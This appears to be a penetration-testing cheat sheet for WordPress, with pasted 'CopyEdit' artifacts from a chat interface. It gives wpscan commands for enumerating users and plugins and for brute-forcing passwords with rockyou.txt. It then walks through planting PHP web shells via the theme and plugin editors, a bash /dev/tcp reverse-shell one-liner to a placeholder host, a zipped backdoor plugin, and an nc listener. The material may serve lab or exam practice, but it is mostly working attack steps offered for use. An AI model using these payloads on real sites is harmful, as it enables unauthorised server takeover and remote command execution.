```
wpscan --url $URL --enumerate p --enumerate t --enumerate u -v
```

```
wpscan --url http://192.168.199.244 --enumerate p --plugins-detection aggressive -o websrv1/wpscan
```
```
wpscan --url http://loly.lc/wordpress --no-update
```

```
wpscan --url http://loly.lc/wordpress -U loly -P /usr/share/wordlists/rockyou.txt -t 100
```

```
 wpscan --url http://192.168.120.50/wordpress/ -t 40 -e u1-1000 --passwords /usr/share/wordlists/rockyou.txt --force 
```


### Reverse shell from plugin edit, add plugin, add pages

## 💣 Option 1: Theme Editor (Easiest if Admin)

If you're **admin**:

- Go to:  
    `Appearance → Theme File Editor`
    
- Open `404.php` or `footer.php`
    
- Replace it with PHP reverse shell:
    

php

CopyEdit

`<?php system($_GET['cmd']); ?>`

Or a one-liner:

php

CopyEdit

`<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/YOURIP/YOURPORT 0>&1'"); ?>`

Or full `php-reverse-shell.php` from:

bash

CopyEdit

`/usr/share/webshells/php/php-reverse-shell.php`

Then access:

arduino

CopyEdit

`http://target.com/wp-content/themes/theme-name/404.php`

Boom: your shell lands.

---

## ⚡ Option 2: Upload PHP Web Shell via Plugin/Media

If you can upload files (admin/editor):

### A. Upload .php in Theme or Plugin Folder (e.g., via Elementor or file upload vuln):

1. Use an image upload bypass trick:
    
    - Upload `.php.png`, then rename if possible.
        
    - Or use file managers like WP File Manager plugin if installed.
        

### B. Use Plugin Editor to Inject Shell:

- Go to: `Plugins → Plugin Editor`
    
- Pick a plugin like Akismet
    
- Inject reverse shell into one of the `.php` files
    
- Trigger by visiting the site
    

---

## 🚀 Option 3: Install a Backdoor Plugin

If you're **admin**, you can directly upload a malicious plugin:

### A. Create a plugin `shell.php`:

php

CopyEdit

`<?php /* Plugin Name: wpwned */ exec("/bin/bash -c 'bash -i >& /dev/tcp/YOURIP/YOURPORT 0>&1'");`

### B. Zip it:

bash

CopyEdit

`zip wpwned.zip shell.php`

### C. Upload it via:

sql

CopyEdit

`Plugins → Add New → Upload Plugin`

Then activate and catch your shell.

---

## 🧲 Listener

On your Kali box:

bash

CopyEdit

`nc -lvnp 4444`

Match the IP/PORT to your shell code.